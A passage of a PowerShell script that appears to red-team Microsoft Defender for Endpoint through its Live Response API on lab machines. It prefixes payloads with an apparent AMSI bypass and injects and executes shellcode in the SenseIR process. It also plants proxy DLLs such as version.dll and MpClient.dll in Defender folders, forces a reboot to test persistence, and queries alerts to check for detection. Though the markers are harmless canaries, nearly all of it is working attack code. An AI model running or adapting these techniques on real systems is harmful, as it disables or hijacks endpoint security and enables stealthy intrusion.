        Write-Output "INJECT_SENSEIR: OK alloc=$allocAddr"
    } else { Write-Output "ALLOC_FAIL: err=$([B17]::GetLastError())" }
    [B17]::CloseHandle($hProc)|Out-Null
} else { Write-Output "OPEN_SENSEIR_FAIL: PPL may block on this machine" }

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{session=1;target_pid=$targetPid;alloc_addr=$allocAddr;method=$method;my_pid=$PID;parent_pid=$ppid;boot_time=$bootTime}|ConvertTo-Json|Set-Content "$outDir\i17d_state.json" -Force
New-Item -Path 'HKLM:\SOFTWARE\iter17d' -Force|Out-Null
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'target_pid' -Value $targetPid -Force
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'alloc_addr' -Value $allocAddr -Force
Write-Output "`nSTATE: target=$targetPid method=$method alloc=$allocAddr"
Write-Output "*** SESSION_1_DONE ***"
'@
$results['B1_INJECT'] = Run-B64 -testName 'B1_INJECT' -machineId $machBId -machineName $machB -code $b1_code -timeout 300

# B2: Session gap
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# B3: Session 2 — verify survived + reuse
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== SESSION_2 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17V{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
Write-Output "STATE_FILE: $(Test-Path $stateFile)"
$regPid=$null
try{$regPid=(Get-ItemProperty 'HKLM:\SOFTWARE\iter17d' -EA SilentlyContinue).target_pid}catch{}
Write-Output "REG_PID: $regPid"

if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "S1: target=$($st.target_pid) method=$($st.method) alloc=$($st.alloc_addr)"
    Write-Output "S1_PID=$($st.my_pid) S2_PID=$PID (new session=$(($st.my_pid-ne$PID)))"

    # For self-parent injection, target_pid IS SenseIR — check if same PID across sessions
    $alive=$false
    if($st.target_pid-gt 0){try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}}
    $sameSenseIR=($st.target_pid-eq$ppid)
    Write-Output "TARGET_ALIVE: $alive SAME_SENSEIR: $sameSenseIR (S1=$($st.target_pid) S2=$ppid)"

    if($alive){
        $hProc=[B17V]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        Write-Output "REOPEN: h=$hProc"
        if($hProc-ne[IntPtr]::Zero){
            # Check S1 marker
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
            Write-Output "INJECTION_SURVIVED: $s1Match"

            # Reuse: new alloc + execute
            Write-Output "`n--- REUSE ---"
            $sc2=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53;$sc2[61]=0x32;$sc2[62]=0x49;$sc2[63]=0xC3
            $alloc2=[B17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
            Write-Output "S2_ALLOC: $alloc2"
            $w2=[IntPtr]::Zero
            [B17V]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
            $oldP2=[uint32]0
            [B17V]::VirtualProtectEx($hProc,$alloc2,[uint32]4096,[uint32]0x20,[ref]$oldP2)|Out-Null
            $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
            Write-Output "S2_VERIFY: $($rb2[60]).$($rb2[61]).$($rb2[62])"
            $ntTh2=[IntPtr]::Zero
            $ntSt2=[B17V]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "S2_NTCRT: status=0x$($ntSt2.ToString('X8')) thread=$ntTh2"
            if($ntTh2-ne[IntPtr]::Zero){
                [B17V]::WaitForSingleObject($ntTh2,[uint32]5000)|Out-Null
                [B17V]::CloseHandle($ntTh2)|Out-Null
                Write-Output "REUSE_SUCCESS: True"
            }
            [B17V]::CloseHandle($hProc)|Out-Null

            $st|Add-Member -NotePropertyName 'session' -NotePropertyValue 2 -Force
            $st|Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $st|Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if($alloc2-ne[IntPtr]::Zero){$st|Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force}
            $st|ConvertTo-Json|Set-Content $stateFile -Force
        }
    } else {
        Write-Output "TARGET_DIED: method=$($st.method) - cross-session FAILED"
    }
}
Write-Output "*** SESSION_2_DONE ***"
'@
$results['B3_VERIFY'] = Run-B64 -testName 'B3_VERIFY' -machineId $machBId -machineName $machB -code $b3_code -timeout 300

# B4: Session gap
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

# B5: Session 3 — final verify + cleanup
$b5_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== SESSION_3 ==="
Write-Output "PID=$PID HOST=$(hostname)"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17F{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "METHOD: $($st.method) SESSIONS: $($st.session)"
    Write-Output "PIDS: S1=$($st.my_pid) S2=$($st.s2_pid) S3=$PID"

    $alive=$false
    if($st.target_pid-gt 0){try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}}
    Write-Output "TARGET_ALIVE_S3: $alive (survived $($st.session) sessions)"

    if($alive){
        $hProc=[B17F]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            # Verify S1 marker
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            Write-Output "S1_MARKER: $($rb[60]).$($rb[61]).$($rb[62])"
            # Verify S2 marker
            if($st.s2_alloc){
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                Write-Output "S2_MARKER: $($rb2[60]).$($rb2[61]).$($rb2[62])"
            }
            Write-Output "SURVIVED_3_SESSIONS: True"

            # Cleanup: free allocations (do NOT TerminateProcess — target is SenseIR, our own parent!)
            if($st.alloc_addr-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.alloc_addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1: done"}
            if($st.s2_alloc-and$st.s2_alloc-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.s2_alloc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2: done"}
            Write-Output "CLEANUP: allocations freed (SenseIR kept alive)"
            [B17F]::CloseHandle($hProc)|Out-Null
        }
    } else { Write-Output "TARGET_DIED_BEFORE_S3" }
    Remove-Item $stateFile -Force -EA SilentlyContinue
}
try{Remove-Item 'HKLM:\SOFTWARE\iter17d' -Recurse -Force -EA SilentlyContinue;Write-Output "REG: deleted"}catch{}
Write-Output "*** SESSION_3_DONE ***"
'@
$results['B5_CLEANUP'] = Run-B64 -testName 'B5_CLEANUP' -machineId $machBId -machineName $machB -code $b5_code -timeout 120
Write-Host "`n=== TEST B COMPLETE ==="

# ##############################################################
# TEST C: CROSS-REBOOT DLL SIDELOAD [$machC]
# Deploy DLLs → reboot → verify survived → load + execute
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST C: CROSS-REBOOT DLL SIDELOAD [$machC]"
Write-Host "######################################################"

# C0: Local DLL compile + library upload
Write-Host "`n--- C0: LOCAL DLL COMPILE ---"
$c0_cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class I17Sideload {
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string user = WindowsIdentity.GetCurrent().Name;
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD: proc=" + proc + " pid=" + pid + " user=" + user + " time=" + DateTime.UtcNow.ToString("o"));
            }
        } catch { }
    }
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode)]
    public static extern int RealGetFileVersionInfoSizeW(string f, out int h);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode)]
    public static extern bool RealGetFileVersionInfoW(string f, int h, int l, IntPtr d);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr b, string s, out IntPtr p, out int l);
    public static string Execute() {
        var p = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + p.Id + " time=" + DateTime.UtcNow.ToString("o") + " canary=I17DLL";
    }
    public static string GetContext() {
        var p = Process.GetCurrentProcess();
        string parent = "unknown";
        try {
            using (var s = new System.Management.ManagementObjectSearcher(
                "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + p.Id)) {
                foreach (var o in s.Get()) {
                    int ppid = Convert.ToInt32(o["ParentProcessId"]);
                    parent = Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                }
            }
        } catch { }
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name + " PID=" + p.Id +
               " HOST=" + System.Net.Dns.GetHostName() + " PARENT=" + parent;
    }
    public static string WriteMarker(string path, string data) {
        try { File.WriteAllText(path, data); return "MARKER: " + path; }
        catch (Exception ex) { return "MARKER_ERR: " + ex.Message; }
    }
}
'@
$localDllPath = Join-Path $PSScriptRoot "i17_sideload.dll"
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory = $false
    $cp.OutputAssembly = $localDllPath
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $compResult = $prov.CompileAssemblyFromSource($cp, $c0_cs)
    if ($compResult.Errors.Count -gt 0) {
        foreach ($e in $compResult.Errors) { Write-Host "  C0_ERR: $($e.ErrorText)" }
    } else {
        Write-Host "  C0_COMPILED: $localDllPath size=$((Get-Item $localDllPath).Length)"
        $testAsm = [Reflection.Assembly]::LoadFile($localDllPath)
        Write-Host "  C0_VERIFY: $($testAsm.GetType('I17Sideload').GetMethod('Execute').Invoke($null, @()))"
    }
} catch { Write-Host "  C0_FAIL: $_" }

# Upload to library
if (Test-Path $localDllPath) {
    Ensure-Token
    try {
        Add-Type -AssemblyName System.Net.Http
        $httpClient = [System.Net.Http.HttpClient]::new()
        $httpClient.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('Bearer', ($script:headers.Authorization -replace '^Bearer ',''))
        $multiContent = [System.Net.Http.MultipartFormDataContent]::new()
        $fileBytes = [IO.File]::ReadAllBytes($localDllPath)
        $fileContent = [System.Net.Http.ByteArrayContent]::new($fileBytes)
        $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::new('application/octet-stream')
        $multiContent.Add($fileContent, 'file', 'i17_sideload.dll')
        $paramContent = [System.Net.Http.StringContent]::new('{"Description":"iter17d sideload","HasParameters":false,"OverrideIfExists":true}', [System.Text.Encoding]::UTF8, 'application/json')
        $multiContent.Add($paramContent, 'ParametersJson')
        $uploadResult = $httpClient.PostAsync("$baseUri/api/libraryfiles", $multiContent).Result
        Write-Host "  C0_UPLOAD: $($uploadResult.StatusCode)"
        $httpClient.Dispose()
    } catch { Write-Host "  C0_UPLOAD_ERR: $_" }
}

# C1a: PutFile DLL to target
Write-Host "[C1a] PutFile i17_sideload.dll..."
Ensure-Token
try {
    $c1a_body = @{
        Comment = "i17d_C1a"
        Commands = @(@{ type='PutFile'; params=@(@{key='FileName';value='i17_sideload.dll'}) })
    } | ConvertTo-Json -Depth 10
    $c1a_resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $c1a_body
    $c1a_id = $c1a_resp.id; Write-Host "[C1a] ActionId=$c1a_id"
    $c1a_end = (Get-Date).AddSeconds(120)
    while ((Get-Date) -lt $c1a_end) {
        Start-Sleep 10; Ensure-Token
        $c1a_st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$c1a_id" -Headers $script:headers
        if ($c1a_st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) { Write-Host "[C1a] $($c1a_st.status)"; break }
    }
} catch { Write-Host "[C1a] ERR: $_" }
Start-Sleep 10

# C1: Deploy DLLs to Defender dirs
$c1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== DLL_DEPLOY ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp=Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

# Find source DLL
$dlDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$sourceDll=$null
if(Test-Path "$dlDir\i17_sideload.dll"){$sourceDll="$dlDir\i17_sideload.dll"}
else{$search=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' -Recurse -Filter 'i17_sideload.dll' -EA SilentlyContinue|Select-Object -First 1;if($search){$sourceDll=$search.FullName}}
if(-not $sourceDll){Write-Output "DLL_NOT_FOUND";Write-Output "*** DEPLOY_FAILED ***";return}
Write-Output "SOURCE: $sourceDll sz=$((Get-Item $sourceDll).Length)"

# Verify via Load(bytes)
try {
    $asm=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($sourceDll))
    Write-Output "EXEC: $($asm.GetType('I17Sideload').GetMethod('Execute').Invoke($null,@()))"
} catch { Write-Output "LOAD_ERR: $_"; return }

# Deploy to Defender dirs
$sourceBytes=[IO.File]::ReadAllBytes($sourceDll)
$targets=@(
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='version.dll'},
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='dbghelp.dll'},
    @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection';Name='wintrust.dll'}
)
$platDir=Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -EA SilentlyContinue|Sort-Object Name -Descending|Select-Object -First 1
if($platDir){$targets+=@{Dir=$platDir.FullName;Name='crypt32.dll'}}
$targets+=@{Dir='C:\Program Files\Windows Defender';Name='MpClient.dll'}

Write-Output "`n--- DEPLOY ---"
$deployed=@()
foreach($t in $targets){
    if(-not(Test-Path $t.Dir)){Write-Output "  SKIP: $($t.Name) dir missing";continue}
    $p=Join-Path $t.Dir $t.Name
    try{
        [IO.File]::WriteAllBytes($p,$sourceBytes)
        if(Test-Path $p){Write-Output "  $($t.Name) -> $($t.Dir): OK sz=$((Get-Item $p).Length)";$deployed+=$p}
        else{Write-Output "  $($t.Name): FAIL"}
    }catch{Write-Output "  $($t.Name) ERR: $_"}
}

# Verify loads
Write-Output "`n--- VERIFY ---"
foreach($dp in $deployed){
    try{
        $a=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp))
        $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null,@())|Out-Null
        Write-Output "  OK: $(Split-Path $dp -Leaf)"
    }catch{Write-Output "  ERR: $(Split-Path $dp -Leaf)"}
}

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{boot_time=$bootTime;pid=$PID;deployed=($deployed-join';');source_sz=$sourceBytes.Length}|ConvertTo-Json|Set-Content "$outDir\i17d_dll.json" -Force
Write-Output "DEPLOYED: $($deployed.Count) DLLs"
Write-Output "*** DEPLOY_DONE ***"
'@
$results['C1_DEPLOY'] = Run-B64 -testName 'C1_DEPLOY' -machineId $machCId -machineName $machC -code $c1_code -timeout 300
Start-Sleep 10

# C2: Reboot
$c2_code = @'
Write-Output "=== REBOOT ==="
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
$r = shutdown.exe /r /t 10 /f /c "I17d sideload reboot" 2>&1
Write-Output "SHUTDOWN: exit=$LASTEXITCODE"
Write-Output "*** REBOOT_10S ***"
'@
$results['C2_REBOOT'] = Run-B64 -testName 'C2_REBOOT' -machineId $machCId -machineName $machC -code $c2_code -timeout 120

# C3: Wait for reboot (via AH DeviceInfo — more reliable)
Write-Host "`n--- WAITING FOR REBOOT ---"
Start-Sleep 90
$maxWait=900; $waitStart=Get-Date; $online=$false; $pollN=0
$machCfqdn = "$machC.ballpit.int"
while(-not $online -and ((Get-Date)-$waitStart).TotalSeconds -lt $maxWait){
    $pollN++; Ensure-Token
    try {
        $q = "DeviceInfo | where DeviceName == '$machCfqdn' or DeviceName == '$machC' | summarize LastSeen=max(Timestamp) by DeviceName | extend MinAgo=datetime_diff('minute', now(), LastSeen)"
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$q}|ConvertTo-Json)
        $ago = if($r.Results.Count -gt 0){[int]$r.Results[0].MinAgo}else{999}
        Write-Host "  Poll $pollN : lastSeen=${ago}min ago (AH)"
        if($ago -lt 10){$online=$true;Write-Host "  ONLINE!"}
    } catch { Write-Host "  Poll $pollN : err" }
    if(-not $online){Start-Sleep 60}
}

if(-not $online){
    Write-Host "TIMEOUT waiting for $machC"
    $results['C3_WAIT']=@{Status='TIMEOUT';Output='offline'}
} else {
    Write-Host "  Waiting 60s for machine to fully boot..."
    Start-Sleep 60

    # C4: Post-reboot — verify DLLs survived + load + execute + reuse
    $c4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== POST_REBOOT ==="
$os=Get-CimInstance Win32_OperatingSystem
$bootTime=$os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime=[math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
Write-Output "BOOT: $bootTime UPTIME: ${uptime}s"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp=Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile="$outDir\i17d_dll.json"
if(Test-Path $stFile){
    $pre=Get-Content $stFile -Raw|ConvertFrom-Json
    Write-Output "PRE_BOOT: $($pre.boot_time) REBOOTED: $($pre.boot_time-ne$bootTime)"
    $deployed=$pre.deployed-split';'
} else {
    Write-Output "STATE: NOT FOUND"
    $deployed=@('C:\Program Files\Windows Defender Advanced Threat Protection\version.dll')
}

# DLL survival
Write-Output "`n--- SURVIVAL ---"
$survived=0;$total=0
foreach($dp in $deployed){
    $total++
    $exists=Test-Path $dp
    $sz=if($exists){(Get-Item $dp).Length}else{0}
    Write-Output "  $(Split-Path $dp -Leaf): $(if($exists){"SURVIVED sz=$sz"}else{'LOST'})"
    if($exists){$survived++}
}
Write-Output "SURVIVAL: $survived/$total"

# Reuse — load persisted assembly + execute
Write-Output "`n--- REUSE ---"
$vdll=($deployed|Where-Object{$_ -like '*version.dll'})|Select-Object -First 1
if(-not $vdll){$vdll=$deployed|Select-Object -First 1}
if($vdll -and (Test-Path $vdll)){
    try {
        $asm=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($vdll))
        $type=$asm.GetType("I17Sideload")
        Write-Output "EXEC: $($type.GetMethod('Execute').Invoke($null,@()))"
        Write-Output "CTX: $($type.GetMethod('GetContext').Invoke($null,@()))"
        $type.GetMethod("WriteMarker").Invoke($null,@("$outDir\i17d_postreboot.txt","POST_REBOOT: host=$(hostname) pid=$PID boot=$bootTime"))|Out-Null
        Write-Output "DLL_REUSE: SUCCESS"
    } catch { Write-Output "REUSE_ERR: $_"; Write-Output "DLL_REUSE: FAILED" }
} else { Write-Output "NO DLL FOUND"; Write-Output "DLL_REUSE: FAILED" }

# Load all surviving DLLs
Write-Output "`n--- LOAD_ALL ---"
foreach($dp in $deployed){
    if(-not(Test-Path $dp)){continue}
    try{
        $a=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp))
        $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null,@())|Out-Null
        Write-Output "  OK: $(Split-Path $dp -Leaf)"
    }catch{Write-Output "  ERR: $(Split-Path $dp -Leaf)"}
}

# Passive sideload check (did MsSense load our DLLs at boot?)
Write-Output "`n--- AUTOLOAD ---"
$canaries=Get-ChildItem "$outDir\i17_autoload_*" -EA SilentlyContinue
if($canaries){
    Write-Output "PASSIVE_SIDELOAD: YES ($($canaries.Count))"
    foreach($cf in $canaries){Write-Output "  $($cf.Name): $(Get-Content $cf.FullName -Raw -EA SilentlyContinue)"}
} else { Write-Output "PASSIVE_SIDELOAD: NO" }

# SenseIR probe
Write-Output "`n--- SENSEIR_PROBE ---"
$sigPr=@"
using System;using System.Runtime.InteropServices;
public class C17P{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sigPr
$siP=Get-Process SenseIR -EA SilentlyContinue|Select-Object -First 1
if($siP){
    foreach($m in @(@{N='SUSPEND_RESUME';V=[uint32]0x800},@{N='TERMINATE';V=[uint32]0x1},@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='VM_WRITE';V=[uint32]0x20})){
        $h=[C17P]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[C17P]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** POST_REBOOT_DONE ***"
'@
    $results['C4_VERIFY'] = Run-B64 -testName 'C4_VERIFY' -machineId $machCId -machineName $machC -code $c4_code -timeout 600
    Start-Sleep 15

    # C5: Cleanup
    $c5_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== CLEANUP ==="
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile="$outDir\i17d_dll.json"
if(Test-Path $stFile){
    $pre=Get-Content $stFile -Raw|ConvertFrom-Json
    foreach($p in ($pre.deployed-split';')){
        Remove-Item $p -Force -EA SilentlyContinue
        Write-Output "  $(Split-Path $p -Leaf): $(if(Test-Path $p){'EXISTS'}else{'removed'})"
    }
}
Remove-Item "$outDir\i17d_dll.json","$outDir\i17d_postreboot.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_autoload_*" -Force -EA SilentlyContinue
Write-Output "*** CLEANUP_DONE ***"
'@
    $results['C5_CLEANUP'] = Run-B64 -testName 'C5_CLEANUP' -machineId $machCId -machineName $machC -code $c5_code -timeout 300
}
Write-Host "`n=== TEST C COMPLETE ==="

# ============================================================
# AH OPSEC AUDIT
# ============================================================
Write-Host "`n######################################################"
Write-Host "# AH OPSEC AUDIT"
Write-Host "######################################################"
Run-AH 'ALERTS' "AlertInfo | where Timestamp > ago(1h) | project Timestamp, Title, Severity, Category | order by Timestamp desc"
Run-AH 'PROCTREE' "DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc"
Run-AH 'IMAGELOAD' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll') | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc"
Run-AH 'FILEWRITE' "DeviceFileEvents | where Timestamp > ago(2h) | where FileName endswith '.dll' | where InitiatingProcessFileName == 'powershell.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc"

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER17D RESULTS ==="
Write-Host "========================================="
$pass=0;$fail=0;$total=0
foreach($key in ($results.Keys|Sort-Object)){
    $total++
    $r=$results[$key]
    $status=if($r.Status -eq 'Succeeded'){$pass++;'PASS'}elseif($r.Status -eq 'TIMEOUT'){$fail++;'TIMEOUT'}else{$fail++;'FAIL'}
    Write-Host "  $key : $status"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total-gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$outFile='C:\Users\akefa\.claude\plans\iter17d_results.txt'
"=== ITER17D RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"MACHINES: A=$machA B=$machB C=$machC" | Out-File $outFile -Append
foreach($key in ($results.Keys|Sort-Object)){
    "`n--- $key ---" | Out-File $outFile -Append
    "Status: $($results[$key].Status)" | Out-File $outFile -Append
    "Output:" | Out-File $outFile -Append
    $results[$key].Output | Out-File $outFile -Append
}
Write-Host "Results: $outFile"
